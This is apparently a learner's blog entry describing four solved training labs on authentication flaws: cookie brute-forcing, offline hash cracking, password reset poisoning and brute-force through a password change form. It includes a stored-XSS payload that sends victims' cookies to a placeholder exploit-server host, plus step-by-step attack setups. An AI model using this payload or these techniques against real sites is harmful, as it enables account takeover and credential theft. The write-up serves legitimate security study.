# Day 40: Four Authentication Labs, Cookie Cracking, XSS-to-Password-Crack, Reset Poisoning, and Brute-Force via Password Change

- Lab: Brute-forcing a stay-logged-in cookie, solved (Practitioner)
- Lab: Offline password cracking, solved (Practitioner)
- Lab: Password reset poisoning via middleware, solved (Practitioner)
- Lab: Password brute-force via password change, solved (Practitioner)

Roadmap: A07 Authentication Failures, 12 of 14 Authentication labs solved. All Apprentice and Practitioner labs now done. 2 Expert labs remain.

## What I learned

### Brute-forcing a stay-logged-in cookie

Logging in with "Stay logged in" checked sets a `stay-logged-in` cookie. Decoding it in Burp's Inspector revealed it is Base64-encoded, and the decoded value looked like `wiener:51dc30ddc473d43a6011e9ebba6ca770`, a username followed by a string the right length and character set to be an MD5 hash.

- The cookie's construction is `base64(username + ':' + md5(password))`. Confirming this meant hashing my own real password with MD5 and checking it matched the decoded cookie exactly
- To brute-force carlos's cookie, an Intruder payload position was set on the `current-password` candidate list, with payload processing rules applied in order before each request: hash with MD5, add the prefix `carlos:`, then Base64-encode the whole result. This reconstructs a full, valid-looking cookie from each candidate password automatically, without manually computing each one by hand
- A successful cookie produces a normal `200` response loading the actual account page, rather than a grep match on specific button text, since the account page itself only renders fully when the cookie is accepted as valid
- One sentence: if a stay-logged-in cookie is just an encoded username and password hash with no server-side secret involved, reconstructing one for any known username is just a matter of hashing and encoding each candidate password the same way the server does

### Offline password cracking

Same cookie construction as lab 1, `username:md5(password)`, but this time the actual cookie had to be stolen first using a stored XSS vulnerability in the comment section, since there was no other way to see carlos's cookie directly.

- Payload posted as a comment: `<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>`. When carlos views the comment, his browser runs this script and redirects him to the exploit server with his own cookies attached as part of the URL, which get logged in the exploit server's access log
- Once decoded, the stolen cookie revealed `carlos:26323c16d5f4dabff3bb136f2460a943`. Rather than brute-forcing this hash against a password list, pasting the hash directly into a search engine found it already catalogued publicly, revealing the plaintext password `onceuponatime` instantly
- One sentence: a hash with no salt is only as strong as whether it has ever been computed and published before, searching for the hash directly skips brute-forcing entirely if someone else already cracked that exact value

### Password reset poisoning via middleware

The password reset email contains a dynamically generated link, and the request that triggers it supports an `X-Forwarded-Host` header, meant for legitimate use when traffic passes through a proxy, to tell the backend what the outward-facing hostname should be.

- Setting `X-Forwarded-Host` to the exploit server's own domain, combined with changing the `username` parameter to `carlos`, causes the server to generate carlos's real, valid reset token, but build his reset link using the attacker's domain instead of the real site's
- When the simulated victim carlos clicks the link in his actual email, his real, valid token gets sent straight to the exploit server's access log as a visible query parameter, since the link itself was pointed there
- The stolen token is then used by taking a legitimate reset link of my own and simply swapping in carlos's stolen token value, since the token itself is what authorizes setting a new password, not which link it arrived through
- One sentence: a header meant for internal routing can poison where a generated link actually points to, turning a password reset email meant for the victim into one that leaks its own token straight to an attacker-controlled server

### Password brute-force via password change

The password change form takes current password and two new password fields. Submitting two different new passwords (so they don't match) avoids locking the account, while still revealing through the error message whether the current password was actually correct.

- Two distinct error messages exist: "Current password is incorrect" when the current password is wrong, versus "New passwords do not match" when the current password was actually right but the two new passwords simply don't match each other. That second message only appears when the guessed current password is correct, making it the signal to watch for
- Changing the `username` field to `carlos` while still using my own session proved the endpoint trusts the submitted username field rather than checking it against who is actually logged in
- Ran an Intruder attack with the username set to carlos, current-password as the payload position, and the two new password fields deliberately kept different from each other, watching for the "New passwords do not match" message to identify the one correct current password: ashley
- One extra wrinkle found while testing: sending a request with two separate Cookie headers both named session (two different session values stacked) also produced the revealing error response directly, without needing a full Intruder run, an unexpected but useful way to get the same signal
- One sentence: an endpoint that trusts a submitted username field instead of checking it against the actual session, combined with an error message that leaks whether a guessed current password was right, turns a password change form into a password oracle for any account

## Key takeaways

- Across today's labs, trusting client-supplied data for identity kept showing up in new forms: a cookie whose contents could be freely reconstructed, a username field in a form body that didn't have to match the real session, and a header meant for proxies that silently controlled where sensitive links pointed
- An unsalted hash is only as safe as whether it has ever been seen and published before. Checking a hash against a search engine before trying to brute-force it can save a lot of time
- A form that gives different, specific error messages for different kinds of wrong input (wrong current password vs. mismatched new passwords) can leak far more than it intends to, since each distinct message becomes its own signal to automate against
- All Authentication labs up through Practitioner are now complete. The two remaining labs are both Expert tier and both brute-force heavy (multiple credentials per request, and a full 2FA code brute-force), the second of which was already solved yesterday with the custom Python script rather than Burp Community's throttled Intruder
